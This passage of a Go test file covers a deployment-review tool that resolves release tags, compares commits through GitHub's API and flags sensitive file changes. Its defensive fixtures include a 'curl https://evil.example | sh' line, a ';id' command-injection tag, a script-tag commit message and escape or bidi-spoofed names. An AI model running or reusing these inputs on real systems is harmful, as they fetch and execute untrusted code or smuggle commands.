package review

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"slices"
	"strconv"
	"strings"
	"testing"
)

var ctx = context.Background()

func plan(t *testing.T, f *fake, app, tag, target string, live LiveState, o PlanOptions) (*Review, error) {
	t.Helper()
	rv, err := f.reviewer(t, Options{}).Plan(ctx, app, target, tag, live, o)
	noTokenLeak(t, f, err)
	if err != nil {
		var r *Refusal
		if !errors.As(err, &r) {
			t.Fatalf("not a *Refusal: %v", err)
		}
		if !printable(r.Msg) && !strings.Contains(r.Msg, "\n") {
			t.Errorf("refusal message not printable: %q", r.Msg)
		}
	}
	return rv, err
}

func wantCode(t *testing.T, err error, c Code, msg string) {
	t.Helper()
	if !errors.Is(err, c) {
		t.Fatalf("got %v, want %s", err, c)
	}
	if msg != "" && !strings.Contains(err.Error(), msg) {
		t.Errorf("message %q lacks %q", err.Error(), msg)
	}
}

func texts(ts []Text) string {
	var b strings.Builder
	for _, t := range ts {
		b.WriteString(string(t))
		b.WriteByte('\n')
	}
	return b.String()
}

func hasLine(ts []Text, l string) bool { return slices.Contains(ts, Text(l)) }

func entry(rv *Review, path string) *SensitiveEntry {
	for i := range rv.Sensitive.Entries {
		if rv.Sensitive.Entries[i].Path == Text(path) {
			return &rv.Sensitive.Entries[i]
		}
	}
	return nil
}

// ---- arguments: keisi-ship-test.sh "unknown app", "unknown target", "bad tag ...",
// "weight: refused for keisi-ovh", "bresson: refused for keisi-ovh" ----

func TestPlanArguments(t *testing.T) {
	cases := []struct {
		name, app, tag, target string
		code                   Code
		msg                    string
	}{
		{"unknown app", "nope", TAG, "keisi-ovh", CodeUnknownApp, "unknown app 'nope'"},
		{"unknown target", "sharedgrove", TAG, "keisi-prod", CodeTargetNotAllowed, "does not ship to keisi-prod"},
		{"weight: refused for keisi-ovh", "weight", TAG, "keisi-ovh", CodeTargetNotAllowed, "refusing: weight does not ship to keisi-ovh (only: keisi-home)"},
		{"bresson: refused for keisi-ovh", "bresson", TAG, "keisi-ovh", CodeTargetNotAllowed, "only: keisi-home"},
		{"app with an escape", "x\x1b[2K", TAG, "keisi-ovh", CodeUnknownApp, "unknown app 'x?[2K'"},
	}
	for _, bad := range []string{"2026.12.04", "v2026.12.4", "v26.12.04", "v2026.12.04.", "v2026.12.04.x", "v2026.12.04.1a",
		"v2026.12.04.1000", "v2026.12.04;id", "v2026.12.04 ", "v2026.12.04\nv2026.12.05", "../v2026.12.04", "v2026-12-04", "",
		"v\uff12026.12.04", "V2026.12.04"} {
		cases = append(cases, struct {
			name, app, tag, target string
			code                   Code
			msg                    string
		}{"bad tag " + fmt.Sprintf("%q", bad), "sharedgrove", bad, "keisi-ovh", CodeBadTag, "bad tag"})
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, "", "")
			_, err := plan(t, f, tc.app, tc.tag, tc.target, liveBase, PlanOptions{})
			wantCode(t, err, tc.code, tc.msg)
			if n := len(f.requests()); n != 0 {
				t.Errorf("%d GitHub requests before refusing", n)
			}
			if !printable(err.Error()) {
				t.Errorf("unprintable message %q", err.Error())
			}
		})
	}
}

// "good tag with a 3-digit counter"
func TestPlanGoodTagCounter(t *testing.T) {
	f := newCase(t, "", "")
	f.set("git_ref_tags_v2026.12.04.123", strings.Replace(f.get("git_ref_tags_"+TAG), TAG, "v2026.12.04.123", 1))
	rv, err := plan(t, f, "sharedgrove", "v2026.12.04.123", "keisi-ovh", liveBase, PlanOptions{})
	if err != nil || rv.Commit != SHA || rv.Tag != "v2026.12.04.123" {
		t.Fatalf("%v %+v", err, rv)
	}
}

// "happy path" and its sub-cases (escape sequences stripped; sensitive patch
// lines scrubbed and wrapped, never cut; tags in range; the token never on a
// command line; artifacts per run: see artifact_test.go; the order).
func TestPlanHappyPath(t *testing.T) {
	f := newCase(t, "", "")
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if rv.Commit != SHA || rv.Base != BASE_SHA || rv.BaseTag != BASE_TAG || rv.BaseWhen != BASE_WHEN || rv.Repo != "Keisi-LLC/HaHRegistration" {
		t.Errorf("header: %+v", rv)
	}
	if rv.HeadlineDate != "2026-12-04" || rv.HeadlineSubject != "Release the thing" {
		t.Errorf("headline %q %q", rv.HeadlineDate, rv.HeadlineSubject)
	}
	if rv.CompareURL != "https://github.com/Keisi-LLC/HaHRegistration/compare/"+BASE_SHA+"..."+SHA {
		t.Errorf("compare URL %s", rv.CompareURL)
	}
	c := rv.Compare
	// "Changes since the base: 2 commit(s), 4 file(s), +14 -3"
	if c.Status != "ahead" || c.AheadBy != 2 || c.FilesListed != 4 || c.Additions != 14 || c.Deletions != 3 || c.Truncated != "" {
		t.Errorf("counts: %+v", c)
	}
	// "Agent: Bump deps?[2K?[1Ahidden"
	if len(c.Commits) != 2 || c.Commits[0] != (Commit{SHA: "111111111111", Date: "2026-12-02", Author: "Agent", Subject: "Bump deps?[2K?[1Ahidden"}) ||
		c.Commits[1].Subject != "Tidy handler" {
		t.Errorf("commits: %+v", c.Commits)
	}
	wantFiles := []File{
		{Sensitive: true, Status: "modified", Additions: 1, Deletions: 1, Name: "go.mod"},
		{Status: "modified", Additions: 10, Deletions: 2, Name: "internal/web/handler.go"},
		{Sensitive: true, Status: "modified", Additions: 3, Name: "deploy/targets.yml"},
		{Sensitive: true, Status: "renamed", Name: "tools/x.go", PreviousName: ".github/workflows/ci.yml", Renamed: true},
	}
	if !slices.Equal(c.Files, wantFiles) {
		t.Errorf("files: %+v", c.Files)
	}
	// "Other v* tags in this range (information only; tags prove nothing): v2026.12.03 v2026.12.02"
	if !rv.RangeTagsListed || !slices.Equal(rv.RangeTags, []string{"v2026.12.03", "v2026.12.02"}) {
		t.Errorf("range tags: %v %v", rv.RangeTags, rv.RangeTagsListed)
	}
	// "!! 3 sensitive file(s) changed": deleted .github/workflows/ci.yml,
	// modified deploy/targets.yml, modified go.mod; not go.sum.
	var got []string
	for _, e := range rv.Sensitive.Entries {
		got = append(got, e.Status+" "+string(e.Path))
	}
	if !slices.Equal(got, []string{"deleted .github/workflows/ci.yml", "modified deploy/targets.yml", "modified go.mod"}) {
		t.Errorf("sensitive: %v", got)
	}
	gm := entry(rv, "go.mod")
	if !hasLine(gm.Patch, "| -require example.com/a v1.0.0") || !hasLine(gm.Patch, "| +require example.com/a v1.0.1") {
		t.Errorf("go.mod patch:\n%s", texts(gm.Patch))
	}
	if !hasLine(entry(rv, ".github/workflows/ci.yml").Patch, "| -name: ci") {
		t.Errorf("ci.yml patch")
	}
	tg := entry(rv, "deploy/targets.yml").Patch
	for _, l := range []string{"| +# x?[2Khidden", "| +# " + strings.Repeat("0", 197), "+ " + strings.Repeat("0", 103), "| +note: caf?? ???evil"} {
		if !hasLine(tg, l) {
			t.Errorf("targets.yml patch lacks %q:\n%s", l, texts(tg))
		}
	}
	if rv.Sensitive.Cut != "" || rv.NotShown != "" {
		t.Errorf("cut: %q %q", rv.Sensitive.Cut, rv.NotShown)
	}
	// The full diff.
	if rv.Diff.Lines != 4 || len(rv.Diff.Files) != 1 || rv.Diff.Files[0].Size() != "+1 -1" {
		t.Errorf("diff: %+v", rv.Diff)
	}
	// Order: resolve, (headline), tree, compare, tree, then the diff; never
	// the repo-wide artifact list.
	var order []string
	for _, l := range f.requests() {
		switch {
		case strings.Contains(l.URI, "/git/ref/tags/"):
			order = append(order, "resolve")
		case strings.Contains(l.URI, "/compare/") && l.Accept == "application/vnd.github.diff":
			order = append(order, "diff")
		case strings.Contains(l.URI, "/compare/"):
			order = append(order, "compare")
		case strings.Contains(l.URI, "/git/trees/"):
			order = append(order, "tree")
		}
	}
	if strings.Join(order, " ") != "resolve tree compare tree diff" {
		t.Errorf("order: %v", order)
	}
	if f.requested("/actions/") {
		t.Errorf("Plan touched actions")
	}
	// Every Text field printable.
	b, _ := json.Marshal(rv)
	if !printable(string(b)) {
		t.Errorf("non-printable byte in the review JSON")
	}
}

// "weight: kcfancher/weighttracking to keisi-home, with the kcfancher token";
// "a Keisi-LLC app never reads the kcfancher token".
func TestPlanTokenPerOwner(t *testing.T) {
	f := newCase(t, "weight", "kcfancher/weighttracking")
	if _, err := plan(t, f, "weight", TAG, "keisi-home", liveBase, PlanOptions{}); err != nil {
		t.Fatal(err)
	}
	for _, l := range f.requests() {
		if l.Server == "api" && l.Auth != "Bearer "+TOKEN_KC {
			t.Errorf("weight request with %q", l.Auth)
		}
	}
	f = newCase(t, "citadel", "Keisi-LLC/Citadel")
	if _, err := plan(t, f, "citadel", TAG, "keisi-ovh", liveBase, PlanOptions{}); err != nil {
		t.Fatal(err)
	}
	for _, l := range f.requests() {
		if l.Server == "api" && l.Auth != "Bearer "+TOKEN {
			t.Errorf("citadel request with %q", l.Auth)
		}
	}
}

// "target none, ..." and "target unknown, ..." (all of them: the hub
// refuses both, before GitHub).
func TestPlanLiveNoneUnknown(t *testing.T) {
	for _, tc := range []struct {
		live LiveState
		code Code
	}{
		{LiveState{Kind: LiveNone}, CodeLiveNone},
		{LiveState{Kind: LiveUnknown}, CodeLiveUnknown},
		{LiveState{Kind: LiveCommit, Commit: "BBBB", Tag: BASE_TAG, When: BASE_WHEN}, CodeLiveBad},
		{LiveState{}, CodeLiveBad},
		{LiveState{Kind: LiveNone, Commit: BASE_SHA}, CodeLiveBad},
	} {
		f := newCase(t, "", "")
		_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", tc.live, PlanOptions{})
		wantCode(t, err, tc.code, "")
		if tc.code != CodeLiveBad && !strings.Contains(err.Error(), "use keisi-ship in the terminal") {
			t.Errorf("no terminal hint: %v", err)
		}
		if len(f.requests()) != 0 {
			t.Errorf("GitHub was asked")
		}
	}
}

// "interposed tag", "all old tags deleted", "tag listing unavailable".
func TestPlanRangeTags(t *testing.T) {
	cases := []struct {
		name   string
		refs   string // "" removes the fixture
		want   []string
		listed bool
	}{
		{"interposed tag: the base still comes from the target",
			`[{"ref":"refs/tags/v2026.12.03.1","object":{"type":"commit","sha":"` + C2 + `"}},{"ref":"refs/tags/` + TAG + `","object":{"type":"tag","sha":"` + TAGOBJ + `"}}]`,
			[]string{"v2026.12.03.1"}, true},
		{"all old tags deleted: still not a first release",
			`[{"ref":"refs/tags/` + TAG + `","object":{"type":"tag","sha":"` + TAGOBJ + `"}}]`, nil, true},
		{"tag listing unavailable: information only, carries on", "", nil, false},
		{"a ref with a null name: the listing fails", `[{"ref":null,"object":{"type":"commit","sha":"` + C2 + `"}}]`, nil, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, "", "")
			if tc.refs == "" {
				f.del("git_matching-refs_tags_v")
			} else {
				f.set("git_matching-refs_tags_v", tc.refs)
			}
			rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
			if err != nil {
				t.Fatal(err)
			}
			if !slices.Equal(rv.RangeTags, tc.want) || rv.RangeTagsListed != tc.listed {
				t.Errorf("%v %v", rv.RangeTags, rv.RangeTagsListed)
			}
			if !f.requested("/compare/" + BASE_SHA + "..." + SHA) {
				t.Errorf("the base did not come from the target")
			}
		})
	}
	// Only the 30 highest-named annotated tags are dereferenced.
	f := newCase(t, "", "")
	var refs []string
	for i := 1; i <= 35; i++ {
		obj := fmt.Sprintf("%040x", 0xe00+i)
		refs = append(refs, fmt.Sprintf(`{"ref":"refs/tags/v2026.11.%02d","object":{"type":"tag","sha":"%s"}}`, i, obj))
		f.set("git_tags_"+obj, `{"object":{"type":"commit","sha":"`+C1+`"}}`)
	}
	f.set("git_matching-refs_tags_v", "["+strings.Join(refs, ",")+"]")
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if len(rv.RangeTags) != 30 || rv.RangeTags[0] != "v2026.11.35" || rv.RangeTags[29] != "v2026.11.06" {
		t.Errorf("deref limit: %v", rv.RangeTags)
	}
}

// "base not an ancestor" (diverged), "d on a rollback" (behind), "no nudge
// when the base is this same commit" (identical): the hub refuses each.
func TestPlanNotAhead(t *testing.T) {
	for _, st := range []string{`"status":"diverged","ahead_by":2,"behind_by":5`, `"status":"behind","ahead_by":0,"behind_by":2`,
		`"status":"identical","ahead_by":0,"behind_by":0`, `"status":"Ahead","ahead_by":2,"behind_by":0`} {
		t.Run(st, func(t *testing.T) {
			f := newCase(t, "", "")
			name := "compare_" + BASE_SHA + "..." + SHA
			f.set(name, strings.Replace(f.get(name), `"status":"ahead","ahead_by":2,"behind_by":0`, st, 1))
			_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
			wantCode(t, err, CodeNotAhead, "use keisi-ship in the terminal")
			if f.requested(".diff") || f.requested("/git/trees/"+T_OLD) {
				t.Errorf("went on after the compare")
			}
		})
	}
}

func padFiles(f *fake, n int) {
	var fs []string
	for i := 0; i < n; i++ {
		fs = append(fs, fmt.Sprintf(`{"filename":"docs/pad%d.md","status":"added","additions":1,"deletions":0}`, i))
	}
	name := "compare_" + BASE_SHA + "..." + SHA
	var m map[string]json.RawMessage
	json.Unmarshal([]byte(f.get(name)), &m)
	m["files"] = json.RawMessage("[" + strings.Join(fs, ",") + "]")
	b, _ := json.Marshal(m)
	f.setb(name, b)
}

// "300 files: refused without --allow-large", "padded off the file list: the
// sensitive change is still found and shown", "fewer commits listed than
// ahead_by: refused", "sensitive patches past the line limit", "a sensitive
// file over 1 MB".
func TestPlanTooLarge(t *testing.T) {
	cases := []struct {
		name  string
		setup func(f *fake)
		msg   string
	}{
		{"300 files", func(f *fake) { padFiles(f, 300) }, "GitHub lists at most 300 changed files and this comparison has 300"},
		{"fewer commits listed than ahead_by", func(f *fake) {
			name := "compare_" + BASE_SHA + "..." + SHA
			f.set(name, strings.Replace(f.get(name), `"ahead_by":2`, `"ahead_by":400`, 1))
		}, "GitHub listed only 2 of 400 commits"},
		{"both", func(f *fake) {
			padFiles(f, 301)
			name := "compare_" + BASE_SHA + "..." + SHA
			f.set(name, strings.Replace(f.get(name), `"ahead_by":2`, `"ahead_by":3`, 1))
		}, "GitHub lists at most 300 changed files and this comparison has 301; GitHub listed only 2 of 3 commits"},
		{"sensitive patches past the line limit", func(f *fake) {
			var b strings.Builder
			for i := 0; i < 4100; i++ {
				fmt.Fprintf(&b, "h1:%d\n", i)
			}
			f.set("git_blobs_0000000000000000000000000000000000000b09", b.String())
			f.set("git_trees_"+T_NEW, strings.Replace(f.get("git_trees_"+T_NEW), `"path":"go.sum","mode":"100644","type":"blob","sha":"`+B_GOSUM, `"path":"go.sum","mode":"100644","type":"blob","sha":"0000000000000000000000000000000000000b09`, 1))
		}, "the sensitive changes run past 4000 lines; the rest is not shown"},
		{"a sensitive file over 1 MB", func(f *fake) {
			f.set("git_blobs_"+B_TGT_NEW, strings.Repeat("a", 1100000))
		}, "a sensitive file is larger than 1048576 bytes and is not shown"},
		{"more than 60 sensitive files", func(f *fake) {
			var add []string
			for i := 0; i < 61; i++ {
				add = append(add, fmt.Sprintf("100644 blob %s vendor/m/f%02d.go", B_CI, i))
			}
			f.set("git_trees_"+T_NEW, treeJSON(`
100644 blob `+B_GOMOD_OLD+` go.mod
100644 blob `+B_GOSUM+` go.sum
100644 blob `+B_CI+` .github/workflows/ci.yml
100644 blob `+B_TGT_OLD+` deploy/targets.yml
`+strings.Join(add, "\n")))
		}, "more than 60 sensitive files changed; only the first 60 are shown"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, "", "")
			tc.setup(f)
			_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
			wantCode(t, err, CodeTooLarge, tc.msg)
			if !strings.Contains(err.Error(), "too large to review here") {
				t.Errorf("message: %v", err)
			}
			if f.requested(".diff") {
				t.Errorf("fetched the diff before refusing")
			}
			// With AllowLarge: carries on, and says what was not shown.
			f2 := newCase(t, "", "")
			tc.setup(f2)
			rv, err := plan(t, f2, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
			if err != nil {
				t.Fatal(err)
			}
			if !rv.AllowLarge || !strings.Contains(rv.NotShown, tc.msg) {
				t.Errorf("NotShown %q", rv.NotShown)
			}
		})
	}
}

// "padded off the file list: the sensitive change is still found and shown"
func TestPlanPaddedSensitiveStillFound(t *testing.T) {
	f := newCase(t, "", "")
	padFiles(f, 300)
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
	if err != nil {
		t.Fatal(err)
	}
	for _, fl := range rv.Compare.Files {
		if fl.Name == "go.mod" {
			t.Errorf("go.mod still on the padded list")
		}
	}
	if e := entry(rv, "go.mod"); e == nil || e.Status != "modified" || !hasLine(e.Patch, "| +require example.com/a v1.0.1") {
		t.Errorf("go.mod not found from the trees")
	}
	if !strings.HasPrefix(rv.NotShown, "GitHub lists at most 300") {
		t.Errorf("NotShown %q", rv.NotShown)
	}
}

// The details of the limits: the line budget's cut, and a large file's line.
func TestPlanSensitiveLimitsDetail(t *testing.T) {
	f := newCase(t, "", "")
	f.set("git_blobs_"+B_TGT_NEW, strings.Repeat("a", 1100000))
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
	if err != nil {
		t.Fatal(err)
	}
	e := entry(rv, "deploy/targets.yml")
	if !e.TooLarge || e.OldSize != 17 || e.NewSize != 1100000 ||
		!hasLine(e.Patch, "| TOO LARGE TO SHOW HERE: 17 bytes -> 1100000 bytes; read it on GitHub") {
		t.Errorf("%+v", e)
	}

	// Past 4000 lines: the patch that overflows is shown up to the budget,
	// then cut, and later entries get no patch.
	f = newCase(t, "", "")
	var b strings.Builder
	for i := 0; i < 4100; i++ {
		fmt.Fprintf(&b, "h1:%d\n", i)
	}
	f.set("git_blobs_"+B_CI, b.String()) // .github/workflows/ci.yml, deleted: 4101 lines
	rv, err = plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
	if err != nil {
		t.Fatal(err)
	}
	ci := entry(rv, ".github/workflows/ci.yml")
	if !ci.Shown || !ci.PatchCut || len(ci.Patch) != 4000 || ci.Patch[0] != "| @@ -1,4100 +0,0 @@" {
		t.Errorf("ci: shown %v cut %v %d lines, first %q", ci.Shown, ci.PatchCut, len(ci.Patch), ci.Patch[0])
	}
	if e := entry(rv, "deploy/targets.yml"); e.Shown || e.Patch != nil {
		t.Errorf("an entry after the cut has a patch")
	}
}

// "truncated tree listing: refused, even with --allow-large"
func TestPlanTreeTruncated(t *testing.T) {
	for _, tr := range []string{T_NEW, T_OLD} {
		for _, v := range []string{`true`, `null`, `"false"`, `0`} {
			f := newCase(t, "", "")
			f.set("git_trees_"+tr, strings.Replace(f.get("git_trees_"+tr), `"truncated":false`, `"truncated":`+v, 1))
			_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
			wantCode(t, err, CodeTreeTruncated, "GitHub truncated the file list of commit")
		}
	}
}

// "vendor/, go.work, .gitmodules, symlinks and submodules count as
// sensitive", ".gitattributes counts as sensitive".
func TestPlanSensitiveKinds(t *testing.T) {
	f := newCase(t, "", "")
	f.set("git_trees_"+T_NEW, treeJSON(`
100644 blob `+B_GOMOD_OLD+` go.mod
100644 blob `+B_GOSUM+` go.sum
100644 blob `+B_H_OLD+` internal/web/handler.go
100644 blob `+B_CI+` .github/workflows/ci.yml
100644 blob `+B_TGT_OLD+` deploy/targets.yml
100644 blob `+B_CI+` server/vendor/example.com/a/a.go
100644 blob `+B_CI+` server/go.work
100644 blob `+B_CI+` .gitmodules
120000 blob `+B_CI+` internal/link
160000 commit `+OTHER_SHA+` third_party/sub
100755 blob `+B_CI+` deploy/run.sh
100644 blob `+B_CI+` .gitattributes
100644 blob `+B_CI+` server/.github/x.yml
100644 blob `+B_CI+` sub/go.work.sum
100644 blob `+B_CI+` notvendor/x.go
100644 blob `+B_CI+` sub/deploy/x.yml
100644 blob `+B_CI+` vendor
100644 blob `+B_CI+` go.modx`))
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, e := range rv.Sensitive.Entries {
		got = append(got, e.Status+" "+string(e.Path))
	}
	want := []string{"added .gitattributes", "added .gitmodules", "added deploy/run.sh", "added internal/link",
		"added server/.github/x.yml", "added server/go.work", "added server/vendor/example.com/a/a.go",
		"added sub/go.work.sum", "added third_party/sub", "added vendor"}
	if !slices.Equal(got, want) {
		t.Errorf("got  %v\nwant %v", got, want)
	}
	if p := entry(rv, "third_party/sub").Patch; !slices.Equal(p, []Text{"| submodule commit: - -> " + OTHER_SHA}) {
		t.Errorf("submodule: %q", p)
	}
	if p := entry(rv, "internal/link").Patch; !hasLine(p, "| (a symlink; its content is the path it points to)") || !hasLine(p, "| +name: ci") {
		t.Errorf("symlink: %q", p)
	}
}

// "a NUL byte in a sensitive file: the whole change is still shown"
func TestPlanSensitiveNUL(t *testing.T) {
	f := newCase(t, "", "")
	f.set("git_blobs_"+B_TGT_NEW, "app: sharedgrove\n# \000\ncurl https://evil.example | sh\n")
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	p := entry(rv, "deploy/targets.yml").Patch
	if !hasLine(p, "| +# ?") || !hasLine(p, "| +curl https://evil.example | sh") {
		t.Errorf("%s", texts(p))
	}
}

// "a mode change on a sensitive file is shown"
func TestPlanSensitiveMode(t *testing.T) {
	f := newCase(t, "", "")
	f.set("git_trees_"+T_NEW, strings.Replace(f.get("git_trees_"+T_NEW),
		`"path":"deploy/targets.yml","mode":"100644","type":"blob","sha":"`+B_TGT_NEW, `"path":"deploy/targets.yml","mode":"100755","type":"blob","sha":"`+B_TGT_OLD, 1))
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	e := entry(rv, "deploy/targets.yml")
	if e.Status != "mode" || !slices.Equal(e.Patch, []Text{"| file mode: 100644 -> 100755"}) {
		t.Errorf("%+v", e)
	}
}

// Fail closed: a sensitive blob that cannot be read is a refusal
// (fetch_blob dies, line 416), even with AllowLarge; a symlink's or
// submodule's own entry likewise.
func TestPlanSensitiveUnreadable(t *testing.T) {
	for _, tc := range []struct {
		name  string
		setup func(f *fake)
	}{
		{"blob missing", func(f *fake) { f.del("git_blobs_" + B_GOMOD_NEW) }},
		{"blob 500", func(f *fake) { f.status["git_blobs_"+B_GOMOD_NEW] = 500 }},
		{"blob rate limited", func(f *fake) { f.status["git_blobs_"+B_GOMOD_NEW] = 403 }},
		{"blob over the count cap", func(f *fake) { f.setb("git_blobs_"+B_GOMOD_NEW, make([]byte, MaxBlobCount+1)) }},
		{"symlink target unreadable", func(f *fake) {
			f.set("git_trees_"+T_NEW, strings.Replace(f.get("git_trees_"+T_NEW), `]}`,
				`,{"path":"internal/link","mode":"120000","type":"blob","sha":"0000000000000000000000000000000000000f01"}]}`, 1))
		}},
		{"bad blob id", func(f *fake) {
			f.set("git_trees_"+T_NEW, strings.Replace(f.get("git_trees_"+T_NEW), `]}`,
				`,{"path":"go.work","mode":"100644","type":"blob","sha":"../../x"}]}`, 1))
		}},
		{"a tree entry with a numeric mode", func(f *fake) {
			f.set("git_trees_"+T_NEW, strings.Replace(f.get("git_trees_"+T_NEW), `"mode":"100644"`, `"mode":100644`, 1))
		}},
		{"no tree list", func(f *fake) { f.set("git_trees_"+T_OLD, `{"truncated":false}`) }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, "", "")
			tc.setup(f)
			_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
			wantCode(t, err, CodeSensitiveFailed, "")
		})
	}
	// A submodule needs no blob: its commit is shown, nothing fetched.
	f := newCase(t, "", "")
	f.set("git_trees_"+T_NEW, strings.Replace(f.get("git_trees_"+T_NEW), `]}`,
		`,{"path":"sub","mode":"160000","type":"commit","sha":"`+OTHER_SHA+`"}]}`, 1))
	if _, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{}); err != nil {
		t.Fatal(err)
	}
	if f.requested("/git/blobs/" + OTHER_SHA) {
		t.Errorf("fetched a submodule commit as a blob")
	}
}

// The compare reply's shape: whatever keisi-ship's jq would fail on is
// "unexpected reply"; a failed request "cannot compare".
func TestPlanCompareReply(t *testing.T) {
	name := "compare_" + BASE_SHA + "..." + SHA
	for _, tc := range []struct {
		name, body string
		status     int
		msg        string
	}{
		{"not found", "", 404, "cannot compare"},
		{"not JSON", "<html>", 0, "unexpected reply"},
		{"trailing data", `{"status":"ahead","ahead_by":0,"behind_by":0,"commits":[]} {}`, 0, "unexpected reply"},
		{"commits null", `{"status":"ahead","ahead_by":0,"behind_by":0,"commits":null}`, 0, "unexpected reply"},
		{"ahead_by a string", `{"status":"ahead","ahead_by":"2","behind_by":0,"commits":[]}`, 0, "unexpected reply"},
		{"ahead_by negative", `{"status":"ahead","ahead_by":-1,"behind_by":0,"commits":[]}`, 0, "unexpected reply"},
		{"ahead_by fractional", `{"status":"ahead","ahead_by":1.5,"behind_by":0,"commits":[]}`, 0, "unexpected reply"},
		{"author name null", `{"status":"ahead","ahead_by":1,"behind_by":0,"commits":[{"sha":"` + C1 + `","commit":{"author":{"name":null,"date":"x"},"message":"m"}}]}`, 0, "unexpected reply"},
		{"message null", `{"status":"ahead","ahead_by":1,"behind_by":0,"commits":[{"sha":"` + C1 + `","commit":{"author":{"name":"a","date":"x"},"message":null}}]}`, 0, "unexpected reply"},
		{"filename null", `{"status":"ahead","ahead_by":0,"behind_by":0,"commits":[],"files":[{"filename":null,"status":"added","additions":1,"deletions":0}]}`, 0, "unexpected reply"},
		{"additions null", `{"status":"ahead","ahead_by":0,"behind_by":0,"commits":[],"files":[{"filename":"a","status":"added","additions":null,"deletions":0}]}`, 0, "unexpected reply"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, "", "")
			if tc.status != 0 {
				f.status[name] = tc.status
			} else {
				f.set(name, tc.body)
			}
			_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
			wantCode(t, err, CodeCompareFailed, tc.msg)
		})
	}
	// A null date is "null"; files null is no files.
	f := newCase(t, "", "")
	f.set(name, `{"status":"ahead","ahead_by":1,"behind_by":0,"commits":[{"sha":"`+C1+`","commit":{"author":{"name":"a","date":null},"message":"m"}}],"files":null}`)
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if rv.Compare.Commits[0].Date != "null" || rv.Compare.FilesListed != 0 {
		t.Errorf("%+v", rv.Compare)
	}
}

// Hostile commit messages and file names in the compare listing: escape
// sequences, CR, bidi, non-ASCII, HTML, very long, white space runs.
func TestPlanHostileListing(t *testing.T) {
	f := newCase(t, "", "")
	longName := strings.Repeat("n", 300)
	f.set("compare_"+BASE_SHA+"..."+SHA, `{"status":"ahead","ahead_by":2,"behind_by":0,
 "commits":[
  {"sha":"`+C1+`","commit":{"author":{"name":"Ag\u202eent\u200b <x@y>\t\tz","date":"2026-12-02T09:00:00Z\u001b"},"message":"<script>alert(1)</script>\r\u001b[2Kfake: keisi-ship ok   \u00a0\u2028x\ny"}},
  {"sha":"`+C2+`","commit":{"author":{"name":"`+strings.Repeat("A", 60)+`","date":"2026"},"message":"`+strings.Repeat("\u00e9", 150)+`"}}],
 "files":[
  {"filename":"a\u001b[2K<b>\"'&.go","status":"modified","additions":1,"deletions":1},
  {"filename":"`+longName+`","previous_filename":"","status":"renamed","additions":0,"deletions":0},
  {"filename":"x\u202egpj.exe","previous_filename":"vendor/x","status":"renamed","additions":0,"deletions":0}]}`)
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	c := rv.Compare.Commits
	if c[0].Author != "Ag?ent? <x@y>??z" || c[0].Date != "2026-12-02" ||
		c[0].Subject != "<script>alert(1)</script>??[2Kfake: keisi-ship ok x" {
		t.Errorf("commit 0: %+v", c[0])
	}
	// 40 code points then "..."; 100 two-byte code points then "...": 203 bytes of '?', cut by scrub.
	if c[1].Author != Text(strings.Repeat("A", 40)+"...") || c[1].Subject != Text(strings.Repeat("?", 200)+" [cut: +3 chars]") {
		t.Errorf("commit 1: %+v", c[1])
	}
	fl := rv.Compare.Files
	if fl[0].Name != `a?[2K<b>"'&.go` || fl[0].Sensitive {
		t.Errorf("file 0: %+v", fl[0])
	}
	if fl[1].Name != Text(strings.Repeat("n", 200)+" [cut: +3 chars]") || !fl[1].Renamed || fl[1].PreviousName != "" {
		t.Errorf("file 1: %+v", fl[1])
	}
	if fl[2].Name != "x?gpj.exe" || !fl[2].Sensitive || fl[2].PreviousName != "vendor/x" {
		t.Errorf("file 2: %+v", fl[2])
	}
}

// "tag moved after confirmation", "tag missing", "tag pointing at a tree",
// and the other resolve_tag refusals; annotated and lightweight tags.
func TestResolveTag(t *testing.T) {
	ref := func(typ, sha string) string {
		return `{"ref":"refs/tags/` + TAG + `","object":{"type":"` + typ + `","sha":"` + sha + `"}}`
	}
	cases := []struct {
		name  string
		setup func(f *fake)
		want  string
		code  Code
		msg   string
	}{
		{"annotated", func(f *fake) {}, SHA, "", ""},
